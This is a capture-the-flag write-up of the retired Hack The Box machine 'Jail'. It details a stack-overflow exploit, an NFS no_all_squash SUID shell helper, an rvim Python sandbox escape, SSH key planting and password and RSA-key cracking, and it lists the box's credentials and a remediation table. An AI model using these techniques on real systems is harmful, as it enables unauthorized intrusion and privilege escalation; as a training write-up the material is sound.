# Hack The Box — Jail

**Platform:** Hack The Box
**Difficulty:** Insane
**OS:** Linux (CentOS/RHEL 7-family)
**Target IP:** 10.10.10.34
**Skills:** Custom-binary stack-based buffer overflow (32-bit, executable stack) with a built-in debug memory leak, NFS `no_all_squash` UID-based privilege abuse, restricted-vim (`rvim`) sandbox escape (GTFOBins), Atbash cipher cryptanalysis, password-mask wordlist generation (`hashcat --stdout`), RAR password cracking, weak RSA private-key recovery
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Jail earns its "Insane" rating through sheer breadth rather than any single exceptionally hard step: a custom network service is vulnerable to a classic stack buffer overflow, but exploiting it reliably only works because the service itself helpfully leaks the target buffer's address in a debug mode. From there, an NFS misconfiguration is used to plant a SUID binary that lands a shell as a second user purely through UID coincidence, a restricted `vim` sudo rule is escaped via a documented GTFOBins technique, and the final push to root runs through a short cryptography/password-cracking gauntlet: an Atbash-ciphered note, a generated wordlist based on a historical trivia answer, a cracked RAR archive, and a cracked RSA private key.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 22 | OpenSSH 6.6.1 |
| 80 | Apache httpd 2.4.6 |
| 111 | rpcbind |
| 2049 | NFS |
| 7411 | daqstream (unidentified — turns out to be a custom service) |
| 20048 | mountd |

The Apache version fingerprints the host as likely **CentOS 7**-family Linux. The combination of `rpcbind`, `nfs`, and `mountd` all being open means NFS shares are very likely exported and worth checking early.

### Web enumeration
Port 80 shows ASCII-art of a jail cell with no further clues in the response headers. Directory brute-forcing finds `/jailuser`, which exposes the **source code of the box's custom service**: `compile.sh`, `jail.c`, and the compiled `jail` binary itself — an unusually generous amount of white-box information handed directly to the attacker, meaning the custom service on port 7411 is clearly the intended entry point and worth analyzing in full before attacking it blind.

### NFS enumeration
```bash
showmount -e 10.10.10.34
```
Two shares are exported, both with an access control list of `*` (any host may mount):
- `/opt` — world-readable, owned by root; contains a script that reads a `checkproc.log` file (not yet useful on its own)
- `/var/nfsshare` — world-writable, owned by root; empty for now, but its write access will matter a great deal later

## Initial Access

**Technique: Stack-based buffer overflow in a custom TCP service, with a self-leaked buffer address**

Reading `jail.c` shows the service implements a small custom authentication protocol over port 7411, accepting `USER`, `PASS`, and `DEBUG` commands, and contains **hardcoded credentials**:
```
creds : admin : 1974jailbreak!
```
`compile.sh` builds the binary with `execstack` explicitly set — meaning the stack segment is marked executable, defeating the DEP/NX protection that would otherwise prevent shellcode planted on the stack from running. Combined with the source showing the password being copied into a fixed-size 16-byte buffer via `strcpy()` with **no length validation**, this is a textbook classic stack-based buffer overflow: supplying a password longer than 16 bytes overwrites adjacent stack memory, including — if the overflow is long enough — the saved return address (EIP on this 32-bit binary).

Normally, exploiting this blind would require defeating ASLR to know where the vulnerable buffer sits in memory on each connection. The service removes that obstacle itself: its undocumented `DEBUG` command, sent before authenticating, causes the server to print the exact runtime address of the vulnerable buffer:
```
nc 10.10.10.34 7411
DEBUG
USER admin
PASS 1974jailbreak!
```
```
Debug: userpass buffer @ 0xffffd610
```
Since this address is observed to stay static across connection attempts (consistent with a statically-linked or non-ASLR-randomized build, or a build/runtime configuration that disables stack ASLR specifically for this binary), the leaked address can be reused reliably rather than needing to be re-leaked per exploitation attempt.

To build the exploit precisely, the binary is attached to with `gdb` directly on the box (via an existing low-privilege access path — in practice this step is done against a local copy of the binary, since the write-up focuses on the exploit-development method rather than remote-only blind exploitation):
```bash
sudo gdb -q -p $(pidof jail)
set follow-fork-mode child
set detach-on-fork off
info inferiors
inferior 1
c
```
A long string of `A`s sent as the password confirms the crash and shows the saved return address fully overwritten — proving control of EIP. The exact offset is found with a cyclic pattern rather than guessing:
```
pattern_create 40
```
```
nc 127.0.0.1 7411
USER admin
PASS AAA%AAsAABAA$AAnAACAA-AA(AADAA;AA)AAEAAa
```
The crash address, read back through `pattern_offset`, confirms EIP is overwritten at **byte 28** of the password input. Confirming with a marker value:
```
python -c 'print("A"*28 + "BBBB")'
```
crashing cleanly at `0x42424242` confirms the exact offset. From here, the exploit is built the standard way for this class of bug: 28 bytes of padding, the leaked buffer address (adjusted by a fixed offset to land inside a predictable NOP-sled/shellcode region) as the new return address, a NOP sled, and `msfvenom`-generated 32-bit Linux shellcode, sent as the `PASS` value. This returns a shell running as the service's account, `nobody`.

## Shell as frank

**Technique: NFS `no_all_squash` export combined with a SUID binary dropped via a shared mount**

`id` on the `nobody` shell shows an SELinux context string in addition to the usual uid/gid/groups output — confirming the box is running under **SELinux** (a mandatory access control layer on top of standard discretionary Unix permissions, common on RHEL/CentOS-family systems), which constrains what `nobody` can directly reach (its own home directory access is blocked, for instance). `sudo -l` as `nobody` reveals a permitted command:
```
(frank) NOPASSWD: /opt/logreader/logreader.sh
```
Rather than pursuing that script directly, re-checking `/etc/exports` shows the key detail that makes the NFS shares genuinely exploitable: both exports are configured with **`no_all_squash`**. NFS's default and much safer behavior ("squashing") maps a connecting client's non-root UID down to a restricted/anonymous identity server-side; `no_all_squash` **disables that mapping for regular (non-root) UIDs**, meaning a file created by local UID 1000 on the attacking machine is stored on the NFS server as being owned by whichever local account on the *server* also happens to have UID 1000 — in this case, `frank`.

This is abused by compiling a small SUID-setting helper program locally (as the attacker's own UID-1000 account) and writing it directly onto the writable `/var/nfsshare` export:
```c
#define _GNU_SOURCE
#include <stdlib.h>
#include <unistd.h>

int main(void) {
    setresuid(1000, 1000, 1000);
    system("/bin/bash");
    return 0;
}
```
```bash
gcc lord.c -o /mnt/nfsshare/lord
chmod 4777 /mnt/nfsshare/lord
```
Because the file is written as UID 1000 over the unsquashed NFS mount, the server stores it as **owned by `frank`** (also UID 1000 on the box), and setting the SUID bit means running it from the box-side shell executes with `frank`'s effective UID regardless of who invokes it:
```
/var/nfsshare/lord
```
This lands a shell as `frank`. For a more stable session, an SSH key is dropped directly into `frank`'s `authorized_keys` (writable from this shell) and used to connect cleanly over port 22 going forward:
```bash
echo "ssh-ed25519 AAAA...nobody@nothing" >> ~/.ssh/authorized_keys
ssh -i ~/keys/ed25519_gen frank@10.10.10.34
```

User flag: `[REDACTED]`

## Shell as adm

**Technique: Restricted-vim (`rvim`) sudo rule escape**

`sudo -l` as `frank` shows a further permitted command:
```
(adm) NOPASSWD: /usr/bin/rvim /var/www/html/jailuser/dev/jail.c
```
**`rvim`** is vim's "restricted mode" — intended to prevent shell escapes, external command execution, and arbitrary file access while still letting a user view/edit one specific file. The usual `vim` shell-escape trick (`:!bash`) is blocked here, as expected of restricted mode. However, restricted mode is documented on **GTFOBins** as bypassable through vim's embedded Python interpreter, since the restriction applies to vim's own `:!`/shell-command features but not necessarily to arbitrary code run through the `:py`/`:python` command if that interface remains enabled:
```
sudo -u adm /usr/bin/rvim /var/www/html/jailuser/dev/jail.c
```
```vim
:py import os; os.execl("/bin/sh", "sh", "-c", "reset; exec sh")
```
This spawns a shell as `adm`. Since the resulting session behaves somewhat unusually (effectively still routed through vim/Python's process context), upgrading to a cleaner interactive shell:
```vim
:py import pty;pty.spawn("/bin/bash")
```

## Privilege Escalation

**Technique: Atbash-cipher note → historical-trivia wordlist → RAR password crack → weak RSA private-key recovery**

Enumerating files owned by `adm` turns up several artifacts in `/var/adm/.keys/` worth working through in sequence:

1. **`note.txt`** — a note from "the Administrator" to Frank, establishing the organization's password policy in-character: *"your password for anything encrypted must be your last name followed by a 4 digit number and a symbol."* This isn't flavor text — it's the literal password format needed for a later step.
2. **`keys.rar`** — described as containing root's SSH public key, but password-protected.
3. **`.local/.frank`** — a file containing what is clearly ciphertext rather than plaintext:
   ```
   Szszsz! Mlylwb droo tfvhh nb mvd kzhhdliw! Lmob z uvd ofxpb hlfoh szev
   Vhxzkvw uiln Zoxzgiza zorev orpv R wrw!!!
   ```
   This decodes cleanly under the **Atbash cipher** — a simple substitution cipher that maps each letter to its mirror position in the alphabet (A↔Z, B↔Y, C↔X, …), i.e. the same operation applied twice returns the original text. Running it through an online solver (such as quipqiup, used generically here) gives:
   ```
   Hahaha! Nobody will guess my new password! Only a few lucky souls have
   Escaped from Alcatraz alive like I did!!!
   ```
   The reference is to the real 1962 Alcatraz escape, whose three participants are historically documented as **John Anglin, Clarence Anglin, and Frank Morris** — and "Frank Morris" immediately connects back to the box's own `frank` user, giving a surname (`Morris`) to slot directly into the password-policy note's format (surname + 4 digits + symbol).

With a surname and a known password shape, a targeted wordlist is generated rather than brute-forcing blindly:
```bash
/opt/hashcat-6.2.5/hashcat.bin --stdout -a 3 Morris?d?d?d?d?s > frank-passwords
```
(`?d?d?d?d` for four digits, `?s` for one symbol, using hashcat's mask-attack syntax purely as a wordlist generator here rather than for hash cracking directly).

`keys.rar` is pulled off the box for offline cracking:
```bash
cp keys.rar /tmp/
chmod 666 /tmp/keys.rar
scp -i ~/keys/ed25519_gen frank@10.10.10.34:/tmp/keys.rar .
```
`rar2john` converts the archive's password protection into a crackable hash format, and running that hash against the targeted wordlist with hashcat recovers the password:
```
creds : Morris1962!
```
```bash
unrar e keys.rar
```
extracts `authorizedkeys.pub` — root's SSH **public** key. A public key alone isn't normally useful for authentication, but this one is deliberately weak: running it through **RsaCtfTool** (a tool that automates a wide range of known RSA attacks — small/shared prime factors, low public exponent, Wiener's attack, and others — against a given public key) with the `--private` flag successfully factors/recovers the corresponding **private** key:
```bash
/opt/RsaCtfTool/RsaCtfTool.py --publickey rootauthorizedsshkey.pub --private
```
With the recovered private key saved and correctly permissioned:
```bash
chmod 600 jail-root
ssh -i jail-root root@10.10.10.34
```
This lands a shell as root.

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Stack buffer overflow in a custom service (port 7411) | Fixed-size buffer filled via `strcpy()` with no length validation, combined with an executable (non-NX) stack | Use bounds-checked string functions (`strncpy`/safer APIs) for all user input; never disable stack protections (NX/DEP) for a network-facing service |
| Debug mode leaking an exploitation-critical memory address | An undocumented `DEBUG` command printed the vulnerable buffer's runtime address with no authentication required | Remove or properly gate debug/diagnostic functionality behind authentication before deployment; never expose raw memory addresses to unauthenticated clients |
| NFS exports with `no_all_squash` | Non-root client UIDs were trusted and mapped directly to matching server-side UIDs, enabling cross-account file ownership abuse | Use `all_squash` (or at minimum `root_squash` with careful UID mapping) on any NFS export reachable by untrusted hosts, and restrict exports to specific trusted client IPs rather than `*` |
| `rvim` sudo rule escapable via embedded Python | Restricted mode blocked shell-escape commands but not vim's Python scripting interface | Disable vim's Python/Perl/Lua interpreter integration (`+python`/`+python3`) entirely for any restricted-mode deployment, or avoid granting `sudo` access to any full-featured editor regardless of "restricted" flags |
| Weak, crackable RSA key | The deployed SSH keypair was vulnerable to automated factorization/known-weakness attacks | Generate SSH keys using modern, adequately-sized parameters from a trusted implementation; never reuse or hand-roll key generation in ways that produce statistically weak keys |
| Predictable password policy | Password composition rule (surname + 4 digits + symbol) was both documented and guessable once the surname was known | Avoid rigid, predictable password-composition policies; use a passphrase approach or enforce genuine randomness/complexity instead of a fixed template |

## Tools Used
- Nmap
- Gobuster/dirb (directory brute-forcing)
- `showmount` / NFS client utilities
- GDB (with pattern-create/pattern-offset helpers)
- msfvenom (shellcode generation)
- GCC
- Netcat
- GTFOBins (`rvim` technique reference)
- quipqiup (Atbash/substitution cipher solving)
- Hashcat (wordlist mask generation + hash cracking)
- `rar2john` / unrar
- RsaCtfTool
